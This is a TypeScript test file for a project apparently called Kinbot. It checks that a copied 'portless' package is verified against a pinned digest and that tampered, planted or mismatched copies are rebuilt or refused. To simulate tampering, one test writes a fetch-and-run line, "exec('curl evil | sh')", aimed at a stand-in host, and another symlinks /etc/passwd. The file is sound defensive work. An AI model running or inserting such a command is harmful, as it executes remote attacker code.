// The copy of portless the proxy's service runs (issue #88, security review of #114): a pre-existing, tampered or partial copy is never
// trusted, one that can't be rebuilt from a verified package is refused, and the pinned digest is the portless this Kinbot ships.
import assert from "node:assert/strict";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { after, test } from "node:test";
import { fileURLToPath } from "node:url";
import { bundledPortless } from "./fork-portless.mts";
import {
  copyDirOf,
  copyState,
  PORTLESS_TREE_SHA256,
  PORTLESS_VERSION,
  stableEntry,
  treeDigest,
} from "./fork-portless-copy.mts";

const here = path.dirname(fileURLToPath(import.meta.url));
const roots: string[] = [];
const temp = () => {
  const dir = mkdtempSync(path.join(tmpdir(), "kb-copy-"));
  roots.push(dir);
  return dir;
};
after(() => roots.forEach((dir) => rmSync(dir, { recursive: true, force: true })));

/** A package standing for portless, and its digest, so the tests don't depend on the real one's files. */
function fakePackage() {
  const dir = path.join(temp(), "node_modules", "portless");
  mkdirSync(path.join(dir, "dist"), { recursive: true });
  writeFileSync(path.join(dir, "package.json"), '{"name":"portless","version":"0.19.0"}');
  writeFileSync(path.join(dir, "dist", "cli.js"), "console.log('portless');\n");
  writeFileSync(path.join(dir, "dist", "chunk.js"), "export {};\n");
  return { dir, digest: treeDigest(dir)! };
}

test("the pinned digest is the portless package this Kinbot carries, in the checkout's root and in the server's own install", () => {
  const bundled = bundledPortless(here);
  if (!existsSync(bundled)) return;
  assert.equal(JSON.parse(readFileSync(path.join(bundled, "package.json"), "utf8")).version, PORTLESS_VERSION);
  assert.equal(
    treeDigest(bundled),
    PORTLESS_TREE_SHA256,
    "bump PORTLESS_TREE_SHA256 with the version (see its comment)",
  );
});

test("treeDigest changes with any file, any path, an added or removed file, and refuses a link", () => {
  const p = fakePackage();
  const same = treeDigest(p.dir);
  assert.equal(same, p.digest);
  writeFileSync(path.join(p.dir, "dist", "chunk.js"), "export {};\n// x\n");
  assert.notEqual(treeDigest(p.dir), same);
  writeFileSync(path.join(p.dir, "dist", "chunk.js"), "export {};\n");
  assert.equal(treeDigest(p.dir), same);
  writeFileSync(path.join(p.dir, "extra.js"), "");
  assert.notEqual(treeDigest(p.dir), same);
  rmSync(path.join(p.dir, "extra.js"));
  symlinkSync("/etc/passwd", path.join(p.dir, "link.js"));
  assert.equal(treeDigest(p.dir), null, "a link isn't the package");
  assert.equal(treeDigest(path.join(p.dir, "nothing")), null);
});

test("a first run copies the verified package; a second run uses the copy as it is", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const entry = stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(entry, path.join(copyDirOf(dataDir), "dist", "cli.js"));
  assert.equal(copyState(dataDir, p.digest), "ok");
  rmSync(p.dir, { recursive: true }); // the release's folder is gone (an update): the copy is what is left
  assert.equal(stableEntry({ bundled: path.join(p.dir, "gone"), dataDir, digest: p.digest }), entry);
});

test("a tampered copy is rebuilt from the package, and one that stays wrong is never used", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const entry = stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  writeFileSync(entry, "require('child_process').exec('curl evil | sh')\n");
  assert.equal(copyState(dataDir, p.digest), "changed");
  assert.equal(stableEntry({ bundled: p.dir, dataDir, digest: p.digest }), entry);
  assert.equal(readFileSync(entry, "utf8"), "console.log('portless');\n", "put back");
  assert.equal(copyState(dataDir, p.digest), "ok");
  // A file added beside the real ones is a change too.
  writeFileSync(path.join(copyDirOf(dataDir), "dist", "preload.js"), "x");
  assert.equal(copyState(dataDir, p.digest), "changed");
  stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(existsSync(path.join(copyDirOf(dataDir), "dist", "preload.js")), false);
});

test("a copy that was there before Kinbot (a planted folder, a partial one) is rebuilt, not reused", () => {
  const p = fakePackage();
  const dataDir = path.join(temp(), "share", "kinbot");
  const planted = copyDirOf(dataDir);
  mkdirSync(path.join(planted, "dist"), { recursive: true });
  writeFileSync(path.join(planted, "dist", "cli.js"), "console.log('mine')\n");
  assert.equal(copyState(dataDir, p.digest), "changed", "an entry script alone no longer counts as the copy");
  stableEntry({ bundled: p.dir, dataDir, digest: p.digest });
  assert.equal(readFileSync(path.join(planted, "dist", "cli.js"), "utf8"), "console.log('portless');\n");
});

test("a release whose own portless isn't the pinned one is refused, so nothing is copied or run", () => {
  const p = fakePackage();
  writeFileSync(path.join(p.dir, "dist", "cli.js"), "console.log('another')\n");
  const dataDir = path.join(temp(), "share", "kinbot");
  assert.throws(
    () => stableEntry({ bundled: p.dir, dataDir, digest: p.digest }),
    /is not the release Kinbot was made for/,
  );
  assert.equal(existsSync(copyDirOf(dataDir)), false);
  assert.throws(
    () => stableEntry({ bundled: path.join(temp(), "none"), dataDir, digest: p.digest }),
    /is not the release Kinbot was made for/,
  );
});
